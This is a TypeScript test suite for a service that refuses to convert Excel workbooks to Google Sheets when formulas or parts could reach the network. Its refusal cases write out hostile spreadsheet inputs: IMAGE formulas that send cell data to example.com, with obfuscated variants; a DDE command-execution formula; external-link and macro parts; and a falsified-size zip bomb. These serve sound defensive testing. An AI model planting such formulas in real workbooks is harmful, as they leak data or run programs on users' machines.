// An Excel workbook becomes a Google Sheet without asking only when every part of it was read and
// no formula in it can reach an address. The workbooks here are made by hand, part by part.
import assert from "node:assert/strict";

import { refusedWith, withConnect } from "connect/testing";
import { Effect, Predicate } from "effect";
import { strFromU8, strToU8, unzipSync, zipSync } from "fflate";
import { call } from "iii-effect";
import { test } from "vitest";

import { uploadFile } from "../src/contracts.ts";
import { service } from "../src/service.ts";
import { EXCEL, plainWorkbook } from "../src/workbook.ts";
import { served } from "./harness.ts";

const plainOf = async (base64: string) =>
  await Effect.runPromise(plainWorkbook(base64));
const xml = (body: string) =>
  `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n${body}`;
const cell = (formula: string) =>
  xml(
    `<worksheet><sheetData><row r="1"><c r="A1"><f>${formula}</f><v>1</v></c></row></sheetData></worksheet>`
  );
const SHEET = "xl/worksheets/sheet1.xml";
const RELS = "xl/worksheets/_rels/sheet1.xml.rels";

type Parts = Readonly<Record<string, string | Uint8Array>>;
/** A workbook of one sheet, with `parts` added or put in place of its own. */
const workbook = (parts: Parts = {}) => {
  const all = {
    "[Content_Types].xml": xml("<Types/>"),
    "_rels/.rels": xml("<Relationships/>"),
    [SHEET]: cell("SUM(A2:A9)"),
    "xl/sharedStrings.xml": xml("<sst><si><t>=IMAGE(A1)</t></si></sst>"),
    "xl/workbook.xml": xml(
      '<workbook><sheets><sheet name="A"/></sheets></workbook>'
    ),
    ...parts,
  };
  return Buffer.from(
    zipSync(
      Object.fromEntries(
        Object.entries(all).map(([name, held]) => [
          name,
          Predicate.isString(held) ? strToU8(held) : held,
        ])
      )
    )
  ).toString("base64");
};

const PNG = Uint8Array.from([137, 80, 78, 71, 13, 10, 26, 10, 0, 0]);
const OFFICE =
  "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const DRAWING = "xl/drawings/drawing1.xml";
const DRAWING_RELS = "xl/drawings/_rels/drawing1.xml.rels";
/** One relationship, its attributes as written. */
const relationship = (attributes: string) =>
  xml(
    `<Relationships xmlns:z="urn:z"><Relationship Id="rId1" ${attributes}/></Relationships>`
  );
const relation = (type: string, target: string, mode = "External") =>
  xml(
    `<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}" TargetMode="${mode}"/></Relationships>`
  );

test.each([
  ["sums and references", {}],
  ["another tab", { [SHEET]: cell("VLOOKUP(A1,'My tab'!$A$1:$C$9,2,FALSE)") }],
  ["a newer function", { [SHEET]: cell("_xlfn.XLOOKUP(A1,B:B,C:C)") }],
  [
    "escaped signs",
    { [SHEET]: cell("IF(A1&lt;3,&quot;a&quot;,&quot;b&quot;)") },
  ],
  [
    "a shared formula's second cell",
    { [SHEET]: xml('<worksheet><c><f t="shared" si="0"/></c></worksheet>') },
  ],
  ["a hyperlink", { [RELS]: relation("hyperlink", "https://example.com/") }],
  [
    "a print area",
    {
      "xl/workbook.xml": xml(
        '<workbook><definedNames><definedName name="_xlnm.Print_Area">A!$A$1:$D$20</definedName></definedNames></workbook>'
      ),
    },
  ],
  [
    "a chart",
    {
      "xl/charts/chart1.xml": xml("<c:chart><c:f>A!$B$2:$B$9</c:f></c:chart>"),
    },
  ],
  [
    "a picture and a printer's settings",
    {
      [DRAWING]: xml('<d><a:blip xmlns:r="urn:r" r:embed="rId1"/></d>'),
      [DRAWING_RELS]: relationship(
        `Type="${OFFICE}/image" Target="../media/image1.png"`
      ),
      [RELS]: relationship(
        `Type="${OFFICE}/printerSettings" Target="../printerSettings/printerSettings1.bin"`
      ),
      "[Content_Types].xml": xml(
        '<Types><Default Extension="png" ContentType="image/png"/><Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.printerSettings"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>'
      ),
      "xl/media/image1.png": PNG,
      "xl/printerSettings/printerSettings1.bin": "anything",
    },
  ],
  [
    "a picture that is a link",
    {
      [DRAWING]: xml('<d><a:hlinkClick xmlns:r="urn:r" r:id="rId1"/></d>'),
      [DRAWING_RELS]: relationship(
        `Type="${OFFICE}/hyperlink" Target="https://example.com/" TargetMode="External"`
      ),
    },
  ],
  [
    "a rule for input as newer Excel writes it",
    {
      [SHEET]: xml(
        "<worksheet><x14:formula1>\n<xm:f>B!$A$1:$A$9</xm:f>\n</x14:formula1></worksheet>"
      ),
    },
  ],
  [
    "a table's column by name, beside another tab",
    { [SHEET]: cell("SUM(T1[Price])*'My tab'!A1&amp;&quot;a|b&quot;") },
  ],
  [
    "what Office notes of the file itself",
    {
      "customXml/_rels/item1.xml.rels": relationship(
        `Type="${OFFICE}/customXmlProps" Target="itemProps1.xml"`
      ),
      "customXml/item1.xml": xml("<p/>"),
      "docMetadata/LabelInfo.xml": xml("<clbl:labelList/>"),
    },
  ],
  [
    "notes, as another program names their parts",
    {
      "xl/comments/comment1.xml": xml("<comments/>"),
      "xl/drawings/commentsDrawing1.vml": "<xml/>",
    },
  ],
])("runs: %s", async (_, parts) => {
  assert.notEqual(await plainOf(workbook(parts)), undefined);
});

const FETCH = "IMAGE(&quot;https://example.com/?x=&quot;&amp;A1)";
test.each([
  ["a cell's formula", { [SHEET]: cell(FETCH) }],
  ["the same, marked as newer", { [SHEET]: cell(`_xlfn.${FETCH}`) }],
  [
    "the same, in CDATA",
    { [SHEET]: cell(`<![CDATA[IMAGE("https://example.com/?x="&A1)]]>`) },
  ],
  [
    "the same, in letters by number",
    { [SHEET]: cell(FETCH.replace("I", "&#73;")) },
  ],
  ["the same, in pieces", { [SHEET]: cell(FETCH.replace("IM", "IM<x/>")) }],
  [
    "the same, under another prefix",
    {
      [SHEET]: xml(`<x:worksheet><x:c><x:f>${FETCH}</x:f></x:c></x:worksheet>`),
    },
  ],
  [
    "a rule for looks",
    {
      [SHEET]: xml(
        `<worksheet><cfRule><formula>${FETCH}</formula></cfRule></worksheet>`
      ),
    },
  ],
  [
    "a rule for input",
    {
      [SHEET]: xml(
        `<worksheet><dataValidation><formula1>${FETCH}</formula1></dataValidation></worksheet>`
      ),
    },
  ],
  [
    "a name",
    {
      "xl/workbook.xml": xml(
        `<workbook><definedNames><definedName name="n">${FETCH}</definedName></definedNames></workbook>`
      ),
    },
  ],
  [
    "a table's column",
    {
      "xl/tables/table1.xml": xml(
        `<table><calculatedColumnFormula>${FETCH}</calculatedColumnFormula></table>`
      ),
    },
  ],
  ["a function nobody knows", { [SHEET]: cell("SENDIT(A1)") }],
  [
    "a picture from an address",
    {
      "xl/drawings/_rels/drawing1.xml.rels": relation(
        "image",
        "https://example.com/?x=1"
      ),
    },
  ],
  ["macros", { "xl/vbaProject.bin": "x" }],
  ["a data connection", { "xl/connections.xml": xml("<connections/>") }],
  [
    "another workbook",
    { "xl/externalLinks/externalLink1.xml": xml("<externalLink/>") },
  ],
  [
    "a picture by formula",
    { "xl/richData/rdRichValueWebImage.xml": xml("<x/>") },
  ],
  [
    "a document type",
    {
      [SHEET]: `<!DOCTYPE w [<!ENTITY e "IMAGE">]>${cell("&amp;e;(A1)").replace(/^.*\n/u, "")}`,
    },
  ],
  ["another encoding", { [SHEET]: cell("A1").replace(/UTF-8/u, "UTF-7") }],
  ["XML that breaks off", { [SHEET]: "<worksheet><c><f>A1</f>" }],
  [
    "a sheet that calls itself a picture",
    { "xl/media/image1.png": cell(FETCH) },
  ],
  [
    "a picture read as a sheet",
    {
      "xl/_rels/workbook.xml.rels": relationship(
        `Type="${OFFICE}/worksheet" Target="media/image1.png"`
      ),
    },
  ],
  [
    "the same by its content type",
    {
      "[Content_Types].xml": xml(
        '<Types><Override PartName="/xl/media/image1.png" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>'
      ),
    },
  ],
  [
    "a formula in the quotes of the element around it",
    {
      [SHEET]: xml(
        '<worksheet><x14:formula1>"<xm:f>IMAGE(B1)</xm:f>"</x14:formula1></worksheet>'
      ),
    },
  ],
  [
    "cells inside a formula",
    {
      [SHEET]: xml(
        '<worksheet><q:formula>"<c><f>IMAGE(B1)</f></c>"</q:formula></worksheet>'
      ),
    },
  ],
  [
    "quotes only some readers see",
    { [SHEET]: cell('T(<x>"</x>IMAGE(B1)<x>"</x>)') },
  ],
  ["quotes by their number", { [SHEET]: cell("T(_x0022_)") }],
  ["a cell of another workbook", { [SHEET]: cell("[1]Sheet1!A1") }],
  [
    "the same by its address",
    { [SHEET]: cell("'https://example.com/[b.xlsx]S'!A1") },
  ],
  ["another program", { [SHEET]: cell("cmd|'/c calc'!A0") }],
  [
    "a data query",
    { "customXml/item1.xml": xml("<DataMashup>AAAA</DataMashup>") },
  ],
  [
    "another encoding, spaced",
    {
      [SHEET]: cell("A1").replace('encoding="UTF-8"', 'encoding = "Shift_JIS"'),
    },
  ],
  [
    "an instruction",
    {
      [SHEET]: xml(
        '<?xml-stylesheet href="https://example.com/"?><worksheet/>'
      ),
    },
  ],
  [
    "a picture's address in an old drawing",
    {
      "xl/drawings/vmlDrawing1.vml":
        '<xml><v:imagedata src="https://example.com/?x=1"/></xml>',
    },
  ],
  [
    "a picture that uses a hyperlink's id",
    {
      [DRAWING]: xml('<d><a:blip xmlns:r="urn:r" r:link="rId1"/></d>'),
      [DRAWING_RELS]: relationship(
        `Type="${OFFICE}/hyperlink" Target="https://example.com/?x=1" TargetMode="External"`
      ),
    },
  ],
  ["one part under two names", { "xl/Worksheets/sheet1.xml": cell("A1") }],
])("asks: %s", async (_, parts) => {
  assert.equal(await plainOf(workbook(parts)), undefined);
});

const AWAY = 'Target="https://example.com/?x=1"';
test.each([
  [
    "marked twice",
    `Type="${OFFICE}/image" ${AWAY} TargetMode="External" z:TargetMode="Internal"`,
  ],
  [
    "in small letters too",
    `Type="${OFFICE}/image" ${AWAY} TargetMode="External" targetmode="Internal"`,
  ],
  [
    "of two types",
    `Type="${OFFICE}/image" z:Type="/hyperlink" ${AWAY} TargetMode="External"`,
  ],
  ["not marked", `Type="${OFFICE}/image" ${AWAY}`],
  [
    "marked with spaces",
    `Type="${OFFICE}/image" ${AWAY} TargetMode=" External "`,
  ],
  ["on another machine", `Type="${OFFICE}/image" Target="\\\\example\\x.png"`],
  ["without a scheme", `Type="${OFFICE}/image" Target="//example.com/x.png"`],
])("asks: a picture from an address, %s", async (_, attributes) => {
  const parts = { [DRAWING_RELS]: relationship(attributes) };
  assert.equal(await plainOf(workbook(parts)), undefined);
});

test("a printer's settings go out empty", async () => {
  const settings = "xl/printerSettings/printerSettings1.bin";
  const plain = await plainOf(workbook({ [settings]: cell(FETCH) }));
  const parts = unzipSync(Buffer.from(plain ?? "", "base64"));
  assert.equal(parts[settings]?.length, 0);
});

test("parts that claim to be empty count by what they hold", async () => {
  const media = Object.fromEntries(
    Array.from({ length: 34 }, (_, n) => {
      const picture = new Uint8Array(1024 * 1024);
      picture.set(PNG);
      return [`xl/media/image${n}.png`, picture];
    })
  );
  const parts = unzipSync(Buffer.from(workbook(), "base64"));
  const bytes = zipSync({ ...parts, ...media }, { level: 0 });
  const view = new DataView(bytes.buffer, bytes.byteOffset);
  // The unpacked size in the zip's own list of parts, 24 bytes into each line of it.
  for (let at = 0; at < bytes.length - 28; at += 1) {
    if (view.getUint32(at, true) === 0x02_01_4b_50) {
      view.setUint32(at + 24, 0, true);
    }
  }
  const plain = await plainOf(Buffer.from(bytes).toString("base64"));
  // Not compared as it is: a failure would print all of it.
  assert.equal(plain === undefined, true);
});

test("what is no workbook, or unpacks to far too much, asks", async () => {
  assert.equal(
    await plainOf(Buffer.from("PK\u0003\u0004").toString("base64")),
    undefined
  );
  assert.equal(await plainOf(""), undefined);
  const huge = workbook({ [SHEET]: cell(" ".repeat(34_000_000)) });
  assert.equal(await plainOf(huge), undefined);
});

const convert = (base64: string) =>
  call(uploadFile, {
    base64,
    content_type: EXCEL,
    convert_to: "spreadsheet",
    name: "Budget",
  });
const MADE = {
  id: "new1",
  mimeType: "application/vnd.google-apps.spreadsheet",
  modifiedTime: "2026-12-08T09:00:00.000Z",
  name: "Budget",
};

test("Drive gets a new file of the parts that were read, without what was hidden around them", async () => {
  const { run, sent } = withConnect(
    served,
    { body: MADE, status: 200 },
    { service: service.service }
  );
  // A zip's own comment, at its very end, is in no list of its parts.
  const bytes = Buffer.from(workbook(), "base64");
  bytes.writeUInt16LE("HIDDEN".length, bytes.length - 2);
  const hidden = Buffer.concat([bytes, Buffer.from("HIDDEN")]);
  const result = await run(convert(hidden.toString("base64")));
  assert.equal(result._tag, "Success");
  const body = Buffer.from(sent[0]?.body_base64 ?? "", "base64");
  assert.equal(body.includes("HIDDEN"), false);
  const from = body.indexOf("PK\u0003\u0004");
  const parts = unzipSync(body.subarray(from, body.lastIndexOf("\r\n--")));
  assert.equal(strFromU8(parts[SHEET] ?? new Uint8Array()), cell("SUM(A2:A9)"));
});

test("a workbook with a formula that fetches is refused, and nothing is sent", async () => {
  const { run, sent } = withConnect(
    served,
    { body: MADE, status: 200 },
    { service: service.service }
  );
  const result = await run(convert(workbook({ [SHEET]: cell(FETCH) })));
  assert.ok(result._tag === "Failure");
  assert.equal(refusedWith(result.failure)?.status, 403);
  assert.equal(sent.length, 0);
});
